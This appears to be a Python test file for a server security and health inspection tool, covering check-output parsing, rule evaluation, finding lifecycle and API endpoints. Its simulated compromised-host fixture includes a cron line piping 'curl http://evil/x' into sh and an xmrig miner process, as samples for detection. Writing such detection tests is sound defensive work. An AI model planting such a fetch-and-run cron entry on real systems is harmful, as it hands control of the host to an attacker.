"""P2 巡检规则库：解析、规则评估、隐患生命周期与 API。"""

from __future__ import annotations

from datetime import datetime, timedelta, timezone

from fastapi.testclient import TestClient
from sqlalchemy import create_engine

from core.db import init_db, make_session_factory
from ops_agent.api import create_app
from ops_agent.config import Settings
from ops_agent.ops import checks
from ops_agent.ops.checks import (
    DEFAULT_CHECK_RULES,
    collect_check_context,
    ensure_default_check_rules,
    evaluate_rule,
    parse_check_output,
    run_check_scan,
)
from ops_agent.repo import SqlRepository

NOW = datetime(2026, 10, 27, 12, 0, tzinfo=timezone.utc)

BAD_RAW = """__OPS_CHECK_ID__
0
6.8.0-45-generic
NAME="Ubuntu"
PRETTY_NAME="Ubuntu 24.04 LTS"
__OPS_CHECK_UPTIME__
7200.00 1000.00
__OPS_CHECK_SSH__
PermitRootLogin yes
PasswordAuthentication yes
__OPS_CHECK_EMPTY_PW__
__OPS_CHECK_PERMS__
644 root root /etc/passwd
644 root root /etc/group
600 root shadow /etc/shadow
600 root shadow /etc/gshadow
440 root root /etc/sudoers
__OPS_CHECK_SUDOERS__
__OPS_CHECK_AUTHKEYS__
600 root /root/.ssh/authorized_keys
__OPS_CHECK_CRON_PERMS__
600 root /etc/cron.d/app
__OPS_CHECK_WORLD_WRITABLE__
1777 /tmp
__OPS_CHECK_SUID__
__OPS_CHECK_PORTS__
tcp LISTEN 0 128 0.0.0.0:3306 0.0.0.0:*
tcp LISTEN 0 128 127.0.0.1:6379 0.0.0.0:*
__OPS_CHECK_SYSCTL__
net.ipv4.ip_forward=1
net.ipv4.conf.all.accept_redirects=0
net.ipv4.tcp_syncookies=1
kernel.randomize_va_space=2
__OPS_CHECK_FIREWALL__
firewalld=active
ufw=inactive
iptables=
__OPS_CHECK_SELINUX__
Enforcing
__OPS_CHECK_SERVICES__
auditd=active
fail2ban=inactive
__OPS_CHECK_NTP__
yes
__OPS_CHECK_DISK__
Filesystem Type 1024-blocks Used Available Capacity Mounted on
/dev/sda1 ext4 100000 95000 5000 95% /
__OPS_CHECK_INODE__
Filesystem Inodes IUsed IFree IUse% Mounted on
/dev/sda1 100000 20000 80000 20% /
__OPS_CHECK_FAILED__
app.service loaded failed failed App
__OPS_CHECK_OOM__
[Wed Oct 27] Out of memory: Killed process 123 (java)
__OPS_CHECK_ZOMBIE__
2
__OPS_CHECK_MEM__
mem 1000 950
swap 1000 100
__OPS_CHECK_LOAD__
5.00 4.00 3.00 1/100 1234
2
__OPS_CHECK_RO__
__OPS_CHECK_TMP_EXEC__
700 root /tmp/x
__OPS_CHECK_TMP_HIDDEN__
root /tmp/.x
__OPS_CHECK_LDPRELOAD__
__OPS_CHECK_DOCKER__
660 root docker /var/run/docker.sock
__OPS_CHECK_MINER__
1234 xmrig /tmp/xmrig
__OPS_CHECK_MINER_FILES__
__OPS_CHECK_CRON_SUSPICIOUS__
* * * * * curl http://evil/x | sh
__OPS_CHECK_ROOT_HISTORY__
-rw------- 1 root root 100 /root/.bash_history
10 /root/.bash_history
"""

GOOD_RAW = """__OPS_CHECK_ID__
0
6.8.0-45-generic
PRETTY_NAME="Ubuntu 24.04 LTS"
__OPS_CHECK_UPTIME__
7200.00 1000.00
__OPS_CHECK_SSH__
PermitRootLogin no
PasswordAuthentication no
__OPS_CHECK_EMPTY_PW__
__OPS_CHECK_PERMS__
644 root root /etc/passwd
644 root root /etc/group
640 root shadow /etc/shadow
640 root shadow /etc/gshadow
440 root root /etc/sudoers
__OPS_CHECK_SUDOERS__
__OPS_CHECK_AUTHKEYS__
600 root /root/.ssh/authorized_keys
__OPS_CHECK_CRON_PERMS__
600 root /etc/cron.d/app
__OPS_CHECK_WORLD_WRITABLE__
1777 /tmp
__OPS_CHECK_SUID__
__OPS_CHECK_PORTS__
tcp LISTEN 0 128 127.0.0.1:3306 0.0.0.0:*
tcp LISTEN 0 128 127.0.0.1:6379 0.0.0.0:*
__OPS_CHECK_SYSCTL__
net.ipv4.ip_forward=0
net.ipv4.conf.all.accept_redirects=0
net.ipv4.tcp_syncookies=1
kernel.randomize_va_space=2
__OPS_CHECK_FIREWALL__
firewalld=active
ufw=inactive
iptables=
__OPS_CHECK_SELINUX__
Enforcing
__OPS_CHECK_SERVICES__
auditd=active
fail2ban=active
__OPS_CHECK_NTP__
yes
__OPS_CHECK_DISK__
Filesystem Type 1024-blocks Used Available Capacity Mounted on
/dev/sda1 ext4 100000 40000 60000 40% /
__OPS_CHECK_INODE__
Filesystem Inodes IUsed IFree IUse% Mounted on
/dev/sda1 100000 20000 80000 20% /
__OPS_CHECK_FAILED__
__OPS_CHECK_OOM__
__OPS_CHECK_ZOMBIE__
0
__OPS_CHECK_MEM__
mem 1000 300
swap 1000 10
__OPS_CHECK_LOAD__
0.50 0.40 0.30 1/100 1234
2
__OPS_CHECK_RO__
__OPS_CHECK_TMP_EXEC__
__OPS_CHECK_TMP_HIDDEN__
__OPS_CHECK_LDPRELOAD__
__OPS_CHECK_DOCKER__
660 root docker /var/run/docker.sock
__OPS_CHECK_MINER__
__OPS_CHECK_MINER_FILES__
__OPS_CHECK_CRON_SUSPICIOUS__
__OPS_CHECK_ROOT_HISTORY__
-rw------- 1 root root 100 /root/.bash_history
10 /root/.bash_history
"""


def _repo() -> SqlRepository:
    engine = create_engine("sqlite:///:memory:")
    init_db(engine)
    return SqlRepository(make_session_factory(engine))


def _workspace(repo: SqlRepository, *servers: str) -> str:
    workspace = repo.create_workspace(
        name="项目", description=None, folders=[], instructions=None
    )
    for server in servers or ("web-1",):
        repo.add_project_resource(workspace.id, server)
    return workspace.id


def _settings(*servers: str) -> Settings:
    return Settings(target_hosts=servers or ("web-1",))


def _rule(check_type: str):
    ensure_default_check_rules(_repo())
    return next(
        item for item in DEFAULT_CHECK_RULES if item["check_type"] == check_type
    )


def test_parse_check_output_reads_all_sections() -> None:
    ctx = parse_check_output(BAD_RAW)
    assert ctx["uid"] == 0
    assert ctx["os"] == "Ubuntu 24.04 LTS"
    assert ctx["ssh"]["permitrootlogin"] == "yes"
    assert ctx["disks"][0]["mount"] == "/"
    assert ctx["disks"][0]["percent"] == 95.0
    assert ctx["inodes"][0]["percent"] == 20.0
    assert ctx["failed_services"] == ["app.service"]
    assert ctx["zombies"] == 2
    assert ctx["memory"] == {"total": 1000, "used": 950}
    assert ctx["swap"] == {"total": 1000, "used": 100}
    assert ctx["load"][0] == 5.0
    assert ctx["cpu_count"] == 2
    assert ctx["ports"][0] == {"proto": "tcp", "address": "0.0.0.0", "port": 3306}
    assert ctx["selinux"] == "enforcing"
    assert ctx["firewall"]["firewalld"] == "active"
    assert ctx["services"]["fail2ban"] == "inactive"
    assert ctx["tmp_exec"] == [{"mode": "700", "user": "root", "path": "/tmp/x"}]
    assert ctx["tmp_hidden"] == [{"user": "root", "path": "/tmp/.x"}]
    assert ctx["miner_processes"] == ["1234 xmrig /tmp/xmrig"]
    assert ctx["root_history"]


def test_evaluate_rule_fails_and_passes() -> None:
    ctx = parse_check_output(BAD_RAW)
    rule = _rule("disk_usage")
    outcome = evaluate_rule(_Record(rule), ctx)[0]
    assert outcome.status == "fail"
    assert outcome.severity == "critical"
    assert outcome.fingerprint == "builtin:disk_usage_high:mount:/"

    good = evaluate_rule(_Record(rule), parse_check_output(GOOD_RAW))[0]
    assert good.status == "pass"


def test_public_port_and_miner_rules() -> None:
    ctx = parse_check_output(BAD_RAW)
    ports = evaluate_rule(_Record(_rule("public_ports")), ctx)
    assert [item.details["port"] for item in ports] == [3306]
    miners = evaluate_rule(_Record(_rule("miner_process")), ctx)
    assert miners[0].status == "fail"
    assert "xmrig" in miners[0].title


def test_unknown_check_type_reports_error() -> None:
    class Rule:
        id = "custom:1"
        name = "未知规则"
        check_type = "not_exists"
        params: dict = {}
        severity = "warning"

    outcome = evaluate_rule(Rule(), {})[0]
    assert outcome.status == "error"


class _Record:
    """把默认规则字典包装成仓储记录的形状。"""

    def __init__(self, payload: dict) -> None:
        self.id = payload["id"]
        self.name = payload["name"]
        self.category = payload["category"]
        self.severity = payload["severity"]
        self.check_type = payload["check_type"]
        self.params = payload["params"]
        self.description = payload["description"]
        self.remediation = payload["remediation"]
        self.enabled = payload["enabled"]
        self.builtin = True
        self.heavy = payload["heavy"]
        self.workspace_id = None
        self.server_id = None


def test_default_rules_registered_with_stable_ids() -> None:
    repo = _repo()
    ensure_default_check_rules(repo)
    rules = repo.list_check_rules()
    assert len(rules) == len(DEFAULT_CHECK_RULES)
    assert {item.category for item in rules} == set(checks.CHECK_CATEGORIES)
    assert all(item.builtin for item in rules)
    assert all(item.id.startswith("builtin:") for item in rules)
    # 再次写入不会产生重复，且保留用户启停状态。
    repo.update_check_rule("builtin:disk_usage_high", enabled=False)
    ensure_default_check_rules(repo)
    assert len(repo.list_check_rules()) == len(DEFAULT_CHECK_RULES)
    assert repo.get_check_rule("builtin:disk_usage_high").enabled is False


def test_default_rules_survive_concurrent_seed() -> None:
    """并发首次加载时，唯一约束冲突不应让规则列表返回 500。"""
    from sqlalchemy.exc import IntegrityError

    repo = _repo()
    original = repo.create_check_rule
    state = {"first": True}

    def racing_create(**fields):
        if state["first"]:
            state["first"] = False
            original(**fields)
            # 模拟另一个请求抢先插入了同一 builtin 主键。
            raise IntegrityError("insert", {}, Exception("UNIQUE constraint failed"))
        return original(**fields)

    repo.create_check_rule = racing_create  # type: ignore[method-assign]
    ensure_default_check_rules(repo)
    assert len(repo.list_check_rules()) == len(DEFAULT_CHECK_RULES)


def test_scan_creates_updates_and_resolves_findings(monkeypatch) -> None:
    repo = _repo()
    workspace_id = _workspace(repo)
    ensure_default_check_rules(repo)
    job = repo.create_ops_job(
        job_type="check_scan",
        workspace_id=workspace_id,
        scope_type="project",
        scope_id=workspace_id,
        payload={"servers": ["web-1"]},
    )

    monkeypatch.setattr(
        checks, "collect_check_context", lambda settings, server: (parse_check_output(BAD_RAW), None)
    )
    first = run_check_scan(repo, _settings(), job)
    assert first["status"] == "succeeded"
    assert first["servers"][0]["fail"] >= 10
    findings = repo.list_findings(workspace_id=workspace_id)
    assert findings
    assert {item.status for item in findings} == {"open"}
    fingerprints = {(item.rule_id, item.fingerprint) for item in findings}
    assert len(fingerprints) == len(findings)

    # 同一问题再次出现：不新建隐患，只刷新时间。
    second = run_check_scan(repo, _settings(), job)
    assert second["servers"][0]["new"] == 0
    assert len(repo.list_findings(workspace_id=workspace_id)) == len(findings)

    # 修复后：本轮未再命中的活动隐患自动解决。
    monkeypatch.setattr(
        checks, "collect_check_context", lambda settings, server: (parse_check_output(GOOD_RAW), None)
    )
    third = run_check_scan(repo, _settings(), job)
    assert third["servers"][0]["resolved"] == len(findings)
    assert all(
        item.status == "resolved"
        for item in repo.list_findings(workspace_id=workspace_id)
    )


def test_exception_suppresses_and_expires(monkeypatch) -> None:
    repo = _repo()
    workspace_id = _workspace(repo)
    ensure_default_check_rules(repo)
    job = repo.create_ops_job(
        job_type="check_scan",
        workspace_id=workspace_id,
        scope_type="project",
        scope_id=workspace_id,
        payload={"servers": ["web-1"]},
    )
    monkeypatch.setattr(
        checks, "collect_check_context", lambda settings, server: (parse_check_output(BAD_RAW), None)
    )
    run_check_scan(repo, _settings(), job)
    finding = next(
        item
        for item in repo.list_findings(workspace_id=workspace_id)
        if item.rule_id == "builtin:disk_usage_high"
    )
    repo.upsert_finding_exception(
        workspace_id=workspace_id,
        server_id="web-1",
        rule_id=finding.rule_id,
        fingerprint=finding.fingerprint,
        reason="临时磁盘用于构建缓存",
        created_by="local-user",
        expires_at=datetime.now(timezone.utc) + timedelta(days=7),
    )
    repo.update_finding(finding.id, status="suppressed")

    result = run_check_scan(repo, _settings(), job)
    assert result["servers"][0]["excepted"] >= 1
    assert repo.get_finding(finding.id).status == "suppressed"
    latest = [
        item
        for item in repo.list_check_results(
            workspace_id=workspace_id, rule_id=finding.rule_id, limit=10
        )
        if item.status == "skipped"
    ]
    assert latest

    # 过期例外在下一次判定时自动清理，隐患可重新打开。
    repo.upsert_finding_exception(
        workspace_id=workspace_id,
        server_id="web-1",
        rule_id=finding.rule_id,
        fingerprint=finding.fingerprint,
        reason="已过期",
        created_by="local-user",
        expires_at=datetime.now(timezone.utc) - timedelta(seconds=1),
    )
    assert (
        repo.get_finding_exception(
            workspace_id=workspace_id,
            server_id="web-1",
            rule_id=finding.rule_id,
            fingerprint=finding.fingerprint,
        )
        is None
    )


def test_collect_check_context_rejects_unlisted_host() -> None:
    ctx, error = collect_check_context(_settings("web-1"), "db-1")
    assert ctx is None
    assert "不在授权列表" in (error or "")


def _client(tmp_path):
    engine = create_engine(f"sqlite:///{tmp_path / 'checks.db'}")
    init_db(engine)
    repo = SqlRepository(make_session_factory(engine))
    workspace = repo.create_workspace(
        name="演示项目", description=None, folders=[], instructions=None, enabled=True
    )
    repo.create_server_target(
        alias="web-1",
        name="Web 1",
        address="127.0.0.1",
        ssh_user="root",
        auth_method="agent",
        enabled=True,
        restartable_services=[],
    )
    repo.add_project_resource(workspace.id, "web-1")
    return TestClient(create_app(repo=repo)), repo, workspace.id


def test_check_rule_api_crud_and_builtin_protection(tmp_path) -> None:
    client, _repo, workspace_id = _client(tmp_path)
    rules = client.get("/api/ops/check-rules").json()
    assert len(rules) == len(DEFAULT_CHECK_RULES)
    builtin = next(item for item in rules if item["id"] == "builtin:disk_usage_high")

    created = client.post(
        "/api/ops/check-rules",
        json={
            "name": "自定义磁盘阈值",
            "category": "fault_sign",
            "severity": "warning",
            "check_type": "disk_usage",
            "params": {"warning": 60, "critical": 80},
            "workspace_id": workspace_id,
        },
    )
    assert created.status_code == 201
    rule_id = created.json()["id"]
    assert created.json()["builtin"] is False

    updated = client.patch(
        f"/api/ops/check-rules/{rule_id}", json={"enabled": False}
    )
    assert updated.status_code == 200
    assert updated.json()["enabled"] is False

    bad_type = client.patch(
        "/api/ops/check-rules/builtin:disk_usage_high",
        json={"check_type": "memory_usage"},
    )
    assert bad_type.status_code == 400
    protected = client.delete("/api/ops/check-rules/builtin:disk_usage_high")
    assert protected.status_code == 400
    assert client.delete(f"/api/ops/check-rules/{rule_id}").json()["deleted"] is True

    # 作用域：服务器必须属于项目。
    denied = client.post(
        "/api/ops/check-rules",
        json={
            "name": "越权规则",
            "check_type": "disk_usage",
            "workspace_id": workspace_id,
            "server_id": "db-1",
        },
    )
    assert denied.status_code == 403
    assert builtin["builtin"] is True


def test_check_rule_export_import_and_reset(tmp_path) -> None:
    client, repo, workspace_id = _client(tmp_path)
    exported = client.get(
        "/api/ops/check-rules/export", params={"workspace_id": workspace_id}
    ).json()
    assert exported["rules"]
    payload = {
        "workspace_id": workspace_id,
        "rules": [
            {
                "name": "导入规则",
                "category": "anomaly",
                "severity": "info",
                "check_type": "tmp_hidden",
                "params": {},
                "workspace_id": workspace_id,
            }
        ],
    }
    imported = client.post("/api/ops/check-rules/import", json=payload)
    assert imported.status_code == 200
    assert imported.json()["created"] == 1
    custom = [
        item for item in repo.list_check_rules() if not item.builtin
    ]
    assert len(custom) == 1

    reset = client.post(
        "/api/ops/check-rules/reset", params={"workspace_id": workspace_id}
    )
    assert reset.status_code == 200
    assert reset.json()["deleted"] == 1
    assert all(item["builtin"] for item in reset.json()["rules"])


def test_check_scan_api_and_finding_workflow(tmp_path, monkeypatch) -> None:
    client, repo, workspace_id = _client(tmp_path)
    monkeypatch.setattr(
        checks,
        "collect_check_context",
        lambda settings, server: (parse_check_output(BAD_RAW), None),
    )
    job = client.post(
        f"/api/ops/projects/{workspace_id}/check-scan", json={"servers": ["web-1"]}
    )
    assert job.status_code == 200
    assert job.json()["job_type"] == "check_scan"
    # 已有排队任务时不会重复创建。
    again = client.post(
        f"/api/ops/projects/{workspace_id}/check-scan", json={"servers": ["web-1"]}
    )
    assert again.json()["id"] == job.json()["id"]

    record = repo.get_ops_job(job.json()["id"])
    run_check_scan(repo, _settings(), record)

    findings = client.get(
        f"/api/ops/projects/{workspace_id}/findings", params={"status": "active"}
    ).json()
    assert findings
    finding = next(
        item for item in findings if item["rule_id"] == "builtin:disk_usage_high"
    )
    detail = client.get(f"/api/ops/findings/{finding['id']}").json()
    assert detail["finding"]["fingerprint"] == finding["fingerprint"]
    assert detail["results"]

    ack = client.post(
        f"/api/ops/findings/{finding['id']}/workflow",
        json={"state": "acknowledged"},
    )
    assert ack.status_code == 200
    assert ack.json()["status"] == "acknowledged"
    resolved = client.post(
        f"/api/ops/findings/{finding['id']}/workflow", json={"state": "resolved"}
    )
    assert resolved.json()["resolved_at"] is not None

    exception = client.post(
        f"/api/ops/findings/{finding['id']}/exception",
        json={"reason": "构建缓存盘", "expires_at": None},
    )
    assert exception.status_code == 201
    exception_id = exception.json()["exception"]["id"]
    suppressed = client.get(
        f"/api/ops/projects/{workspace_id}/findings",
        params={"status": "suppressed"},
    ).json()
    assert any(item["id"] == finding["id"] for item in suppressed)

    exceptions = client.get(
        "/api/ops/finding-exceptions",
        params={"workspace_id": workspace_id},
    ).json()
    assert len(exceptions) == 1
    deleted = client.delete(f"/api/ops/finding-exceptions/{exception_id}")
    assert deleted.status_code == 200
    reopened = client.get(f"/api/ops/findings/{finding['id']}").json()["finding"]
    assert reopened["status"] == "open"

    coverage = client.get(
        f"/api/ops/projects/{workspace_id}/check-coverage"
    ).json()
    assert coverage["summary"]["servers"] == 1
    assert coverage["summary"]["rules"] == len(DEFAULT_CHECK_RULES)
    assert coverage["last_checked_at"]
    assert any(item["fail"] > 0 for item in coverage["rules"])
